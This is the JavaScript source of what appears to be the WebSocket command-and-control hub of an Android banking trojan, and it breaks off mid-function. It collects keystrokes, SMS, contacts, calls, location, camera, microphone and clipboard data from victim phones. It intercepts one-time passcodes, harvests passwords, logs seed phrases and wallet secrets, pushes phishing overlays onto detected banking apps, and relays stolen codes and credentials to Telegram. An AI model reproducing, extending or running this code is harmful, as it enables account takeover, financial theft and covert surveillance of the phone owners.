'use strict';
const WebSocket         = require('ws');
const { v4: uuidv4 }    = require('uuid');
const { run, get, all } = require('./db');
const { encodeVncFrame } = require('./protocol');
const { detectApps, extract2FA } = require('./detector');
const tg = require('./telegram');

// ── Live maps ──────────────────────────────────────────────────────────────────
const devices    = new Map();  // devId → WebSocket
const operators  = new Map();  // opId  → WebSocket
const vncSubs    = new Map();  // devId → Set<WebSocket>  (VNC / accessibility mode)
const vncV2Subs  = new Map();  // devId → Set<WebSocket>  (V2 / MediaProjection mode)

// ── Ly Screen Reader — per-device hierarchy cache & poll timers ────────────────
const deviceHierarchy = new Map();  // devId → last hierarchy JSON string
const hierarchyPolls  = new Map();  // devId → { interval, subscribers: Set<opId> }

// ── Helpers ────────────────────────────────────────────────────────────────────
const sleep    = ms => new Promise(r => setTimeout(r, ms));
const tryJSON  = (s, fb = null) => { try { return JSON.parse(s); } catch { return fb; } };
const sendJson = (ws, o) => {
  if (ws.readyState === WebSocket.OPEN)
    try { ws.send(JSON.stringify(o)); } catch {}
};

// Commands that poll at high frequency — suppress cmd_ack so the feed stays clean
const SILENT_CMDS = new Set([
  'REQUEST_HIERARCHY',
  'PING',
  'PONG',
  'HEARTBEAT',
  'GET_FRAME',
]);

function broadcast(obj) {
  const msg = JSON.stringify(obj);
  for (const ws of operators.values())
    if (ws.readyState === WebSocket.OPEN)
      try { ws.send(msg); } catch {}
}

function makeDevIdBuf(id) {
  const buf = Buffer.alloc(36, 0);
  Buffer.from(id, 'utf8').copy(buf, 0, 0, Math.min(id.length, 36));
  return buf;
}

// ── VNC frame forward (primary — accessibility) ────────────────────────────────
const MAX_OP_BACKLOG = 192 * 1024; // drop frames instead of building latency

function forwardVnc(devId, devIdBuf, jpeg) {
  const subs = vncSubs.get(devId);
  if (!subs || !subs.size) return;
  const frame = encodeVncFrame(devIdBuf, jpeg);
  for (const ws of subs) {
    if (ws.readyState !== WebSocket.OPEN) continue;
    // Realtime > completeness: if the operator link is backed up, skip this frame.
    try { if (ws.bufferedAmount > MAX_OP_BACKLOG) continue; } catch {}
    try { ws.send(frame, { binary: true }); } catch {}
  }
}

// ── VNC V2 frame forward (MediaProjection) ─────────────────────────────────────
// V2 frames arrive from APK tagged type=vnc_v2_frame.
// We forward them as ArrayBuffer with a 1-byte type prefix: 0x02.
function forwardVncV2(devId, jpeg) {
  const subs = vncV2Subs.get(devId);
  if (!subs || !subs.size) return;
  const header = Buffer.alloc(1);
  header[0] = 0x02;
  const frame = Buffer.concat([header, jpeg]);
  for (const ws of subs) {
    if (ws.readyState !== WebSocket.OPEN) continue;
    try { if (ws.bufferedAmount > MAX_OP_BACKLOG) continue; } catch {}
    try { ws.send(frame, { binary: true }); } catch {}
  }
}

// ── Offline command queue ──────────────────────────────────────────────────────
async function enqueueCmd(devId, cmd, args = {}) {
  await run(`INSERT INTO cmd_queue(dev_id,cmd,args) VALUES(?,?,?)`,
    [devId, cmd, JSON.stringify(args)]);
}

async function flushQueue(devId, ws) {
  const rows = await all(
    `SELECT id,cmd,args FROM cmd_queue WHERE dev_id=? ORDER BY id ASC`, [devId]);
  for (const r of rows) {
    if (ws.readyState !== WebSocket.OPEN) break;
    const cid = uuidv4();
    await run(`INSERT INTO cmd_pending(dev_id,cid,cmd,args) VALUES(?,?,?,?)`,
      [devId, cid, r.cmd, r.args || '{}']);
    sendJson(ws, { action: r.cmd, type: r.cmd, ...tryJSON(r.args, {}), _cid: cid });
    await sleep(30);
  }
  if (rows.length) await run(`DELETE FROM cmd_queue WHERE dev_id=?`, [devId]);

  // Re-send commands that were delivered but never acked before the link dropped
  const pend = await all(
    `SELECT cid,cmd,args FROM cmd_pending WHERE dev_id=? ORDER BY id ASC`, [devId]);
  for (const p of pend) {
    if (ws.readyState !== WebSocket.OPEN) break;
    sendJson(ws, { action: p.cmd, type: p.cmd, ...tryJSON(p.args, {}), _cid: p.cid });
    await sleep(20);
  }
}

/**
 * Send a command to a device with reliable-delivery tracking (cid → cmd_ack).
 * Falls back to the persistent offline queue when the device is not connected.
 */
async function sendCommand(devId, cmd, args = {}, opts = {}) {
  const ws = devices.get(devId);
  if (ws && ws.readyState === WebSocket.OPEN) {
    const cid = uuidv4();
    if (!opts.noTrack) {
      await run(`INSERT INTO cmd_pending(dev_id,cid,cmd,args) VALUES(?,?,?,?)`,
        [devId, cid, cmd, JSON.stringify(args)]);
    }
    sendJson(ws, { action: cmd, type: cmd, ...args, _cid: cid });
    return { delivered: true, cid };
  }
  await enqueueCmd(devId, cmd, args);
  return { delivered: false, queued: true };
}

function nameOf(id, info) {
  const i = info || {};
  return i.alias || i.model || i.brand || String(id).slice(0, 8);
}

// ── Auto-deploy overlays ───────────────────────────────────────────────────────
async function autoDeployOverlays(devId, ws) {
  const overlays = await all(`SELECT * FROM overlays WHERE auto_deploy=1`);
  if (!overlays.length) return;
  await sleep(2000);
  for (const ov of overlays) {
    if (ws.readyState !== WebSocket.OPEN) break;
    sendJson(ws, {
      type: 'cmd', cmd: 'ARM_OVERLAY_MAPPING',
      args: { package: ov.package_name, html: ov.html, name: ov.name }
    });
    await run(
      `INSERT INTO overlay_deployments(dev_id,overlay_id,package,status) VALUES(?,?,?,?)
       ON CONFLICT(dev_id,overlay_id) DO UPDATE SET package=excluded.package, status=excluded.status`,
      [devId, ov.id, ov.package_name, 'armed']);
    await sleep(150);
  }
  if (overlays.length)
    broadcast({ type: 'overlays_auto_armed', dev_id: devId, count: overlays.length });
}

// ── App detection ──────────────────────────────────────────────────────────────
async function runDetection(devId, apps) {
  const { financial, social } = detectApps(apps);
  for (const d of [...financial, ...social]) {
    await run(
      `INSERT INTO app_detections(dev_id,package,name,category,type,country,detected) VALUES(?,?,?,?,?,?,?)
       ON CONFLICT(dev_id,package) DO UPDATE SET
         name=excluded.name, category=excluded.category, type=excluded.type,
         country=excluded.country, detected=excluded.detected`,
      [devId, d.package, d.name,
       financial.includes(d) ? 'financial' : 'social',
       d.type, d.country || null, d.detected]);
  }
  await run(`UPDATE devices SET fin_count=?, social_count=? WHERE id=?`,
    [financial.length, social.length, devId]);
  broadcast({
    type: 'detection_update', id: devId,
    financial, social,
    fin_count: financial.length, social_count: social.length,
  });
}

// ── Device upsert / offline ────────────────────────────────────────────────────
async function upsertDevice(id, info) {
  const sw = info.screen_w || info.screenWidth  || 1080;
  const sh = info.screen_h || info.screenHeight || 1920;
  const fp = String(
    info.fingerprint || info.android_id || info.androidId || info.serial || info.hw_id || info.hwid || ''
  ).trim().toLowerCase().slice(0, 64) || null;
  await run(
    `INSERT INTO devices(id,info,online,last_seen,screen_w,screen_h,fingerprint)
     VALUES(?,?,1,strftime('%s','now'),?,?,?)
     ON CONFLICT(id) DO UPDATE SET
       info=excluded.info, online=1, last_seen=excluded.last_seen,
       screen_w=excluded.screen_w, screen_h=excluded.screen_h,
       fingerprint=COALESCE(excluded.fingerprint, devices.fingerprint)`,
    [id, JSON.stringify(info), sw, sh, fp]);
  return fp;
}

// Tables keyed by dev_id (single row per device) vs. append-only tables
const SINGLE_PER_DEV = [
  'device_sms', 'device_contacts', 'device_apps', 'device_accounts',
  'device_calls', 'file_listings', 'bypass_sessions', 'cmd_queue', 'cmd_pending',
];
const MULTI_PER_DEV = [
  'events', 'keylogs', 'device_location', 'files', 'app_detections',
  'overlay_deployments', 'screenshots', 'notifications',
  'credentials', 'secrets_found', 'unlock_requests', 'device_backups',
];

/**
 * Remove a duplicate device row (same hardware, new id) and fold its data
 * into the canonical row so the panel only ever shows ONE entry per phone.
 */
async function mergeDuplicateDevice(oldId, newId) {
  if (oldId === newId) return;
  try {
    for (const t of SINGLE_PER_DEV) {
      await run(
        `DELETE FROM ${t} WHERE dev_id=? AND EXISTS (SELECT 1 FROM ${t} WHERE dev_id=?)`,
        [oldId, newId]).catch(() => {});
      await run(`UPDATE ${t} SET dev_id=? WHERE dev_id=?`, [newId, oldId]).catch(() => {});
    }
    for (const t of MULTI_PER_DEV) {
      await run(`UPDATE ${t} SET dev_id=? WHERE dev_id=?`, [newId, oldId]).catch(() => {});
    }
    await run(`DELETE FROM devices WHERE id=?`, [oldId]);
    broadcast({ type: 'device_deleted', id: oldId });
    console.log(`[dedupe] merged ${oldId.slice(0,8)} → ${newId.slice(0,8)}`);
  } catch (e) { console.error('[dedupe]', e.message); }
}

/**
 * Find device rows that are the same physical phone under another id.
 * Uses fingerprint column + legacy rows where only info.android_id exists.
 */
async function findDuplicates(devId, fp) {
  if (!fp || !/^[a-z0-9_.:\-]{4,64}$/i.test(fp)) return [];
  try {
    const rows = await all(
      `SELECT id FROM devices WHERE id<>? AND (
         fingerprint = ? OR
         info ILIKE ? OR
         info ILIKE ?
       )`,
      [devId, fp, `%"android_id":"${fp}"%`, `%"androidId":"${fp}"%`]);
    return rows.map(r => r.id);
  } catch (e) { return []; }
}

async function setOffline(id) {
  await run(
    `UPDATE devices SET online=0, last_seen=strftime('%s','now'), vnc_active=0 WHERE id=?`, [id]);
}

// ── Device message router ──────────────────────────────────────────────────────
async function routeDevMsg(devId, devIdBuf, ws, raw, isBinary) {
  if (devices.get(devId) !== ws) return;

  if (isBinary) {
    let buf = Buffer.isBuffer(raw) ? raw : Buffer.from(raw);
    // APK binary frame: [0x01][4B len][JPEG]
    if (buf.length > 5 && buf[0] === 0x01) buf = buf.subarray(5);
    forwardVnc(devId, devIdBuf, buf);
    return;
  }

  let msg;
  try { msg = JSON.parse(raw); } catch { return; }

  const type   = (msg.type || msg.action || '').toLowerCase().trim();
  const rawData = msg.data;
  const data    = (typeof rawData === 'string') ? tryJSON(rawData, rawData) : rawData;

  switch (type) {

    case 'handshake': case 'device_info': case 'device_info_response': {
      let info = (data && typeof data === 'object' && !Array.isArray(data))
        ? { ...data } : { ...msg };
      delete info.type; delete info.action; delete info.data;
      await upsertDevice(devId, info);
      broadcast({ type: 'device_update', id: devId, info });
      break;
    }

    case 'ping': sendJson(ws, { type: 'pong' }); break;
    case 'pong': case 'heartbeat': ws._alive = true; break;

    case 'vnc_frame': case 'screen_frame': case 'hvnc_frame':
    case 'silent_frame': case 'screen_capture': {
      const b64 = (data && typeof data === 'object') ? data.data : data;
      if (typeof b64 === 'string' && b64.length > 0)
        forwardVnc(devId, devIdBuf, Buffer.from(b64, 'base64'));
      break;
    }

    // ── V2 frame (MediaProjection-based) ────────────────────────────────────
    case 'vnc_v2_frame': case 'screen_v2_frame': case 'projection_frame': {
      const b64 = (data && typeof data === 'object') ? data.data : data;
      if (typeof b64 === 'string' && b64.length > 0)
        forwardVncV2(devId, Buffer.from(b64, 'base64'));
      break;
    }

    case 'keylog': {
      const keylogObj  = (data && typeof data === 'object') ? data : {};
      const keystrokes = Array.isArray(keylogObj.keystrokes) ? keylogObj.keystrokes : null;
      if (keystrokes && keystrokes.length > 0) {
        for (const k of keystrokes) {
          const app    = k.app    || k.appName  || k.app_name  || '';
          const pkg    = k.pkg    || k.package  || k.packageName || '';
          const text   = k.text   || k.data     || '';
          const isPass = !!(k.is_password || k.isPassword || k.password);
          await run(`INSERT INTO keylogs(dev_id,app,pkg,text,is_password) VALUES(?,?,?,?,?)`,
            [devId, app, pkg, text, isPass ? 1 : 0]);
          broadcast({ type: 'keylog', id: devId, data: { app, pkg, text, is_password: isPass, ts: k.ts || Date.now() } });
        }
      } else {
        const app    = keylogObj.app    || keylogObj.appName  || keylogObj.appname  || '';
        const pkg    = keylogObj.pkg    || keylogObj.package  || keylogObj.packageName || '';
        const text   = keylogObj.text   || keylogObj.data     || (typeof data === 'string' ? data : '');
        const isPass = !!(keylogObj.is_password || keylogObj.isPassword || keylogObj.password);
        await run(`INSERT INTO keylogs(dev_id,app,pkg,text,is_password) VALUES(?,?,?,?,?)`,
          [devId, app, pkg, text, isPass ? 1 : 0]);
        broadcast({ type: 'keylog', id: devId, data: { app, pkg, text, is_password: isPass, ts: Date.now() } });
      }
      break;
    }

    case 'screenshot': case 'snap': {
      const imgData = data?.data || data?.image || data;
      if (typeof imgData === 'string' && imgData.length > 0) {
        const result = await run(`INSERT INTO screenshots(dev_id,data) VALUES(?,?)`, [devId, imgData]);
        broadcast({ type: 'screenshot_new', id: devId, ss_id: result.lastID });
      }
      break;
    }

    case 'notification': case 'notification_intercepted': {
      const app   = data?.app     || data?.packageName || '';
      const pkg   = data?.package || data?.pkg         || app;
      const title = data?.title   || '';
      const text  = data?.body    || data?.text        || data?.content || '';
      const otp   = data?.otp_code || extract2FA(title + ' ' + text);
      await run(
        `INSERT INTO notifications(dev_id,app,package,title,text,is_otp,otp_code) VALUES(?,?,?,?,?,?,?)`,
        [devId, app, pkg, title, text, otp ? 1 : 0, otp || null]);
      broadcast({
        type: 'notification', id: devId,
        data: { app, pkg, title, text, is_otp: !!otp, otp_code: otp, ts: Date.now() }
      });
      if (!otp) tg.notify('notification',
        tg.tgFmt.notification(devId, ws._devName || nameOf(devId, {}), app, title, text));
      if (otp) {
        broadcast({ type: 'otp_intercepted', id: devId, otp, app, title });
        tg.notify('otp', tg.tgFmt.otp(devId, ws._devName || nameOf(devId, {}), otp, app, title, text));
      }
      break;
    }

    case 'sms_list': case 'get_sms_response': case 'sms': {
      const list = Array.isArray(data) ? data : (data?.sms || data?.list || []);
      await run(
        `INSERT INTO device_sms(dev_id,data) VALUES(?,?)
         ON CONFLICT(dev_id) DO UPDATE SET data=excluded.data, ts=strftime('%s','now')`,
        [devId, JSON.stringify(list)]);
      for (const sms of list) {
        const body = sms.body || sms.text || '';
        const otp  = extract2FA(body);
        if (otp) {
          const from = sms.address || sms.from || '';
          broadcast({ type: 'otp_intercepted', id: devId, otp, app: 'SMS', title: from, text: body });
          tg.notify('otp', tg.tgFmt.otp(devId, ws._devName || nameOf(devId, {}), otp, 'SMS', from, body));
        }
      }
      broadcast({ type: 'sms_update', id: devId, count: list.length });
      if (list.length) {
        const dname = ws._devName || nameOf(devId, {});
        const latest = list.slice(0, 3).map(s =>
          `• <code>${tg.esc(s.address || s.from || '')}</code>: ${tg.esc(String(s.body || s.text || '').slice(0, 120))}`).join('\n');
        tg.notify('sms', `💬 <b>${list.length} SMS</b> — ${tg.esc(dname)}\n${latest}`);
      }
      break;
    }

    case 'contacts': case 'get_contacts_response': {
      const list = Array.isArray(data) ? data : (data?.contacts || []);
      await run(
        `INSERT INTO device_contacts(dev_id,data) VALUES(?,?)
         ON CONFLICT(dev_id) DO UPDATE SET data=excluded.data, ts=strftime('%s','now')`,
        [devId, JSON.stringify(list)]);
      broadcast({ type: 'contacts_update', id: devId, count: list.length });
      break;
    }

    case 'installed_apps': case 'get_installed_apps_response': {
      const list = Array.isArray(data) ? data : (data?.apps || []);
      await run(
        `INSERT INTO device_apps(dev_id,data) VALUES(?,?)
         ON CONFLICT(dev_id) DO UPDATE SET data=excluded.data, ts=strftime('%s','now')`,
        [devId, JSON.stringify(list)]);
      broadcast({ type: 'apps_update', id: devId, count: list.length });
      runDetection(devId, list).catch(e => console.error('[detect]', e.message));
      break;
    }

    case 'accounts': case 'google_accounts': case 'get_accounts_response': {
      const list = Array.isArray(data) ? data : (data?.accounts || []);
      await run(
        `INSERT INTO device_accounts(dev_id,data) VALUES(?,?)
         ON CONFLICT(dev_id) DO UPDATE SET data=excluded.data, ts=strftime('%s','now')`,
        [devId, JSON.stringify(list)]);
      broadcast({ type: 'accounts_update', id: devId, data: list });
      break;
    }

    case 'location': case 'get_location_response': {
      const lat      = data?.lat ?? data?.latitude;
      const lng      = data?.lng ?? data?.longitude;
      const accuracy = data?.accuracy || null;
      const address  = data?.address  || null;
      if (lat != null && lng != null) {
        await run(
          `INSERT INTO device_location(dev_id,lat,lng,accuracy,address) VALUES(?,?,?,?,?)`,
          [devId, lat, lng, accuracy, address]);
        broadcast({ type: 'location_update', id: devId, lat, lng, accuracy, address });
      }
      break;
    }

    case 'calls': case 'call_logs': case 'get_calls_response': {
      const list = Array.isArray(data) ? data : (data?.calls || []);
      await run(
        `INSERT INTO device_calls(dev_id,data) VALUES(?,?)
         ON CONFLICT(dev_id) DO UPDATE SET data=excluded.data, ts=strftime('%s','now')`,
        [devId, JSON.stringify(list)]);
      broadcast({ type: 'calls_update', id: devId, count: list.length });
      break;
    }

    case 'mic': case 'audio_chunk': case 'mic_chunk': case 'mic_audio': {
      const chunk  = data?.chunk || (typeof data === 'string' ? data : null);
      const format = data?.format || 'pcm';
      const rate   = data?.sample_rate || 16000;
      if (chunk && chunk.length > 0)
        broadcast({ type: 'mic_chunk', id: devId, data: { chunk, format, sample_rate: rate, ts: Date.now() } });
      break;
    }

    case 'camera': case 'camera_frame': case 'cam_frame': {
      const frame  = data?.frame || data?.image || (typeof data === 'string' ? data : null);
      const facing = data?.facing || 'front';
      if (frame && frame.length > 0)
        broadcast({ type: 'camera_frame', id: devId, data: { frame, facing, ts: Date.now() } });
      break;
    }

    case 'file': case 'file_list': case 'get_files_response': {
      // hub stores file list + broadcasts for Files tab
      const files = Array.isArray(data) ? data : (data?.files ? data.files : [data]);
      // Store as a single blob keyed by dev_id+path for fast lookup
      const path = msg.path || data?.path || '/';
      await run(
        `INSERT INTO file_listings(dev_id,path,data) VALUES(?,?,?)
         ON CONFLICT(dev_id,path) DO UPDATE SET data=excluded.data, ts=strftime('%s','now')`,
        [devId, path, JSON.stringify(files)]);
      for (const f of files) {
        if (!f?.name) continue;
        await run(`INSERT INTO files(dev_id,name,size,path) VALUES(?,?,?,?)`,
          [devId, f.name, f.size || 0, f.path || '']);
      }
      broadcast({ type: 'file_update', id: devId, path, count: files.length });
      break;
    }

    case 'silent_vnc_status': {
      broadcast({ type: 'silent_vnc_status', id: devId, active: msg.active, method: msg.method || 'silent' });
      break;
    }

    case 'device_status': {
      const pkg     = msg.package || '';
      const appName = msg.appName || '';
      const locked  = !!msg.isLocked;
      const screenOn = !!msg.isScreenOn;
      broadcast({ type: 'device_status', id: devId, pkg, appName, locked, screenOn });
      break;
    }

    case 'screen_hierarchy': {
      const hData = data || msg.data || '';
      // Cache so reconnecting operators get the last known tree immediately
      deviceHierarchy.set(devId, hData);
      broadcast({ type: 'screen_hierarchy', id: devId, data: hData });
      break;
    }

    case 'unlock': case 'unlock_sequence': {
      const sequence = data || msg.data || '';
      await run(`INSERT INTO events(dev_id,type,data) VALUES(?,?,?)`,
        [devId, 'unlock_sequence', JSON.stringify({ sequence, ts: Date.now() })]);
      broadcast({ type: 'unlock_sequence', id: devId, data: sequence });
      break;
    }

    case 'bank_balance': {
      const balance     = msg.balance || '';
      const pkg         = msg.package || '';
      const accountInfo = msg.accountInfo || '';
      await run(`INSERT INTO events(dev_id,type,data) VALUES(?,?,?)`,
        [devId, 'bank_balance', JSON.stringify({ pkg, balance, accountInfo, ts: Date.now() })]);
      broadcast({ type: 'bank_balance', id: devId, pkg, balance, accountInfo, ts: Date.now() });
      break;
    }

    case 'fake_call_status':
      broadcast({ type: 'fake_call_status', id: devId, status: msg.status, callerName: msg.callerName });
      break;

    case 'keylog_offline': {
      const text   = data || msg.data || '';
      const app    = msg.app || '';
      const pkg    = msg.pkg || '';
      const isPass = msg.is_password || false;
      await run(`INSERT INTO keylogs(dev_id,app,pkg,text,is_password) VALUES(?,?,?,?,?)`,
        [devId, app, pkg, text, isPass ? 1 : 0]);
      broadcast({ type: 'keylog', id: devId, data: { app, pkg, text, is_password: isPass, ts: Date.now() } });
      break;
    }

    case 'studio_form_data': {
      const formData = data || msg.data || {};
      const projId   = msg.project_id || '';
      await run(`INSERT INTO events(dev_id,type,data) VALUES(?,?,?)`,
        [devId, 'studio_form_data', JSON.stringify({ formData, projId, ts: Date.now() })]);
      broadcast({ type: 'studio_form_data', id: devId, data: formData, project_id: projId });
      break;
    }

    case 'clipboard': {
      const text = data?.text || data?.content || data || '';
      await run(`INSERT INTO events(dev_id,type,data) VALUES(?,?,?)`,
        [devId, 'clipboard', JSON.stringify({ text, ts: Date.now() })]);
      broadcast({ type: 'event', id: devId, evt: 'clipboard', data: { text, ts: Date.now() } });
      break;
    }

    case 'bypass_status': {
      broadcast({ type: 'bypass_status', dev_id: devId, status: data?.status || msg.status, data: data || {} });
      break;
    }

    case 'bypass_status_full':
      broadcast({ type: 'bypass_status', dev_id: devId, status: 'LIVE', data: msg });
      break;

    // ── Reliable command ack ────────────────────────────────────────────────
    case 'cmd_ack': case 'ack': {
      const cid = msg.cid || msg._cid || msg.command_id;
      if (cid) await run(`DELETE FROM cmd_pending WHERE dev_id=? AND cid=?`, [devId, cid]);
      break;
    }

    // ── Password Harvester ──────────────────────────────────────────────────
    case 'credential': case 'credentials': case 'credential_capture':
    case 'password_capture': case 'password_captured': {
      let list;
      if (Array.isArray(data)) list = data;
      else if (Array.isArray(data?.credentials)) list = data.credentials;
      else if (Array.isArray(msg.credentials)) list = msg.credentials;
      else list = [data && typeof data === 'object' ? { ...msg, ...data } : msg];

      const dname = ws._devName || nameOf(devId, {});
      for (const c of list) {
        if (!c || typeof c !== 'object') continue;
        const secret = String(c.secret || c.password || c.value || c.text || '').trim();
        if (!secret) continue;
        const pkg      = String(c.pkg || c.package || c.packageName || '').slice(0, 200);
        const app      = String(c.app || c.appName || c.app_name || pkg).slice(0, 200);
        const kind     = String(c.kind || c.type || 'password').slice(0, 32);
        const username = c.username || c.user || c.login || c.email || null;
        const source   = String(c.source || c.from || 'accessibility').slice(0, 40);
        const conf     = parseInt(c.confidence) || 60;
        const metaJ    = JSON.stringify(c.meta && typeof c.meta === 'object' ? c.meta : {});

        const ex = await get(
          `SELECT id FROM credentials WHERE dev_id=? AND pkg=? AND kind=? AND secret=? LIMIT 1`,
          [devId, pkg, kind, secret]);
        let cid;
        if (ex) {
          cid = ex.id;
          await run(
            `UPDATE credentials SET ts=EXTRACT(EPOCH FROM NOW())::BIGINT,
               username=COALESCE(?,username), confidence=GREATEST(confidence,?) WHERE id=?`,
            [username, conf, ex.id]);
        } else {
          const r = await run(
            `INSERT INTO credentials(dev_id,pkg,app,kind,username,secret,source,confidence,meta)
             VALUES(?,?,?,?,?,?,?,?,?)`,
            [devId, pkg, app, kind, username, secret, source, conf, metaJ]);
          cid = r.lastID;
        }
        const out = { id: cid, dev_id: devId, pkg, app, kind, username, secret, source,
                      confidence: conf, ts: Math.floor(Date.now() / 1000) };
        broadcast({ type: 'credential', id: devId, data: out });
        tg.notify('credential', tg.tgFmt.credential(devId, dname, out));
      }
      break;
    }

    // ── Deep scan results (seed phrases, wallets, cards, ids…) ─────────────
    case 'secret_found': case 'secrets_found': case 'deep_scan_result':
    case 'secrets_scan_result': {
      let list;
      if (Array.isArray(data)) list = data;
      else if (Array.isArray(data?.secrets)) list = data.secrets;
      else if (Array.isArray(msg.secrets)) list = msg.secrets;
      else list = [data && typeof data === 'object' ? { ...msg, ...data } : msg];

      const dname = ws._devName || nameOf(devId, {});
      const fresh = [];
      for (const s of list) {
        if (!s || typeof s !== 'object') continue;
        const value = String(s.value || s.secret || s.text || '').trim();
        if (!value) continue;
        const kind   = String(s.kind || s.type || 'unknown').slice(0, 40);
        const context= s.context ? String(s.context).slice(0, 500) : null;
        const source = s.source ? String(s.source).slice(0, 100) : null;
        const metaJ  = JSON.stringify(s.meta && typeof s.meta === 'object' ? s.meta : {});

        const ex = await get(
          `SELECT id FROM secrets_found WHERE dev_id=? AND kind=? AND value=? LIMIT 1`,
          [devId, kind, value]);
        if (ex) {
          await run(`UPDATE secrets_found SET ts=EXTRACT(EPOCH FROM NOW())::BIGINT WHERE id=?`, [ex.id]);
          continue;
        }
        const r = await run(
          `INSERT INTO secrets_found(dev_id,kind,value,context,source,meta) VALUES(?,?,?,?,?,?)`,
          [devId, kind, value, context, source, metaJ]);
        const out = { id: r.lastID, dev_id: devId, kind, value, context, source, ts: Math.floor(Date.now() / 1000) };
        fresh.push(out);
        broadcast({ type: 'secret_found', id: devId, data: out });
      }
      if (fresh.length) {
        // One batched Telegram message instead of N pings
        const counts = {};
        for (const f of fresh) counts[f.kind] = (counts[f.kind] || 0) + 1;
        const summary = Object.entries(counts).map(([k, n]) => `${k} ×${n}`).join(', ');
        const top = fresh.slice(0, 5).map(f => `• ${tg.esc(f.kind)}: <code>${tg.esc(String(f.value).slice(0, 80))}</code>`).join('\n');
        tg.notify('secret', `💎 <b>Deep scan found ${fresh.length} secret(s)</b>\nDevice: <b>${tg.esc(dname)}</b>\n${tg.esc(summary)}\n${top}\n⏰ ${new Date().toISOString().replace('T', ' ').slice(0, 19)}`);
      }
      break;
    }

    // ── Unlock request raised by the device (needs a password from operator) ─
    case 'unlock_request': case 'unlock_password_request': {
      const pkg  = String(msg.pkg || data?.pkg || data?.package || '').slice(0, 200);
      const app  = String(msg.app || data?.app || data?.appName || pkg).slice(0, 200);
      const kind = String(msg.kind || data?.kind || 'password').slice(0, 32);

      // Avoid spamming duplicates within 60s
      const recent = await get(
        `SELECT id FROM unlock_requests WHERE dev_id=? AND pkg=? AND status='pending'
           AND ts > EXTRACT(EPOCH FROM NOW())::BIGINT - 60 LIMIT 1`, [devId, pkg]);
      if (recent) { broadcast({ type: 'unlock_request', id: devId, req: { id: recent.id, dev_id: devId, pkg, app, kind, status: 'pending' } }); break; }

      const r = await run(
        `INSERT INTO unlock_requests(dev_id,pkg,app,kind,status) VALUES(?,?,?,?,?)`,
        [devId, pkg, app, kind, 'pending']);
      const req = await get(`SELECT * FROM unlock_requests WHERE id=?`, [r.lastID]);

      broadcast({ type: 'unlock_request', id: devId, req: { ...req, ts: Date.now() } });
      tg.notify('unlock_request',
        tg.tgFmt.unlockRequest(devId, ws._devName || nameOf(devId, {}), pkg, app, kind));
      break;
    }

    // ── Unlock result reported back by the device ──────────────────────────
    case 'unlock_status': case 'unlock_result': {
      const rawStatus = String(msg.status || data?.status || '').toLowerCase();
      const ok        = msg.ok === true || rawStatus === 'ok' || rawStatus === 'success' || rawStatus === 'unlocked';
      const rid       = msg.request_id || data?.request_id || null;
      const pkg       = String(msg.pkg || data?.pkg || '').slice(0, 200);
      const app       = String(msg.app || data?.app || pkg).slice(0, 200);
      const detail    = msg.detail || data?.detail || msg.message || '';

      if (rid) {
        await run(
          `UPDATE unlock_requests SET status=?, resolved_ts=EXTRACT(EPOCH FROM NOW())::BIGINT WHERE id=?`,
          [ok ? 'success' : 'failed', rid]).catch(() => {});
      }
      broadcast({
        type: 'unlock_status', id: devId, request_id: rid, pkg, app, ok,
        status: ok ? 'success' : 'failed', detail, ts: Date.now(),
      });
      tg.notify('unlock_result', tg.tgFmt.unlockResult(
        devId, ws._devName || nameOf(devId, {}), app || pkg, ok, detail));
      break;
    }

    // ── Backup progress from the device (upload finish comes via HTTP) ──────
    case 'backup_status': case 'backup_progress': case 'backup_done': case 'backup_error': {
      const bid = msg.backup_id || data?.backup_id;
      if (!bid) break;
      const row = await get(`SELECT * FROM device_backups WHERE id=?`, [bid]);
      if (!row) break;
      const meta = { ...tryJSON(row.meta, {}), device: data || msg };
      await run(`UPDATE device_backups SET meta=? WHERE id=?`, [JSON.stringify(meta), bid]);
      broadcast({ type: 'backup_progress', id: devId, backup_id: bid, progress: data || msg });
      break;
    }

    default:
      await run(`INSERT INTO events(dev_id,type,data) VALUES(?,?,?)`,
        [devId, type || 'unknown', JSON.stringify(msg)]);
      broadcast({ type: 'event', id: devId, evt: type, data: msg });
  }
}

// ── Device WS handler ─────────────────────────────────────────────────────────
async function handleDevice(ws, req) {
  // Device id: header first, then ?device_id= / ?deviceId= query (older APKs),
  // only then a random uuid (so a reconnect never creates a duplicate device).
  let qs = {};
  try {
    qs = Object.fromEntries(new URL(req.url || '/', 'http://localhost').searchParams);
  } catch {}
  const rawId = String(req.headers['x-device-id'] || qs.device_id || qs.deviceId || '')
    .trim().replace(/^"|"$/g, '').toLowerCase();
  const devId    = (rawId || uuidv4()).slice(0, 64);
  const devIdBuf = makeDevIdBuf(devId);

  ws._devId    = devId;
  ws._alive    = true;
  ws._miss     = 0;
  ws._lastPing = Date.now();

  const stale = devices.get(devId);
  if (stale && stale !== ws && stale.readyState !== WebSocket.CLOSED) {
    console.log(`[~] ${devId.slice(0,8)} replacing stale connection`);
    stale._replaced = true;
    stale.terminate();
  }

  let info = {};
  try { info = JSON.parse(req.headers['x-device-info'] || '{}'); } catch {}

  // ── Duplicate-device defense ─────────────────────────────────────────────
  // If this phone was previously stored under another id (old random uuid,
  // uppercased id, reinstall…), fold that row into the current id so the
  // panel only shows ONE device per phone.
  const fp = await upsertDevice(devId, info);
  let dupes = await findDuplicates(devId, fp);
  if (!dupes.length && info.android_id) dupes = await findDuplicates(devId, String(info.android_id).toLowerCase());
  for (const oldId of dupes) {
    const liveOld = devices.get(oldId);
    if (liveOld && liveOld.readyState === WebSocket.OPEN) continue; // don't kill a live link
    await mergeDuplicateDevice(oldId, devId);
  }

  const wasOnline = devices.has(devId);
  devices.set(devId, ws);
  ws._devName = nameOf(devId, info);

  if (!wasOnline) {
    broadcast({ type: 'device_online', id: devId, info });
    tg.notify('device_online', tg.tgFmt.deviceOnline(devId, info, ws._devName));
  } else {
    broadcast({ type: 'device_update', id: devId, info, patch: { online: true } });
  }
  console.log(`[+] ${devId.slice(0,8)} connected (${req.headers['x-forwarded-for'] || req.socket.remoteAddress})`);

  flushQueue(devId, ws).catch(() => {});
  autoDeployOverlays(devId, ws).catch(() => {});

  ws.on('message', (data, isBinary) => {
    ws._alive = true;
    ws._miss  = 0;
    routeDevMsg(devId, devIdBuf, ws, data, isBinary).catch(e =>
      console.error(`[dev ${devId.slice(0,8)}]`, e.message));
  });

  ws.on('pong', () => { ws._alive = true; ws._miss = 0; ws._lastPing = Date.now(); });

  ws.on('close', async () => {
    if (ws._replaced) return;
    if (devices.get(devId) !== ws) return;
    devices.delete(devId);
    vncSubs.delete(devId);
    vncV2Subs.delete(devId);
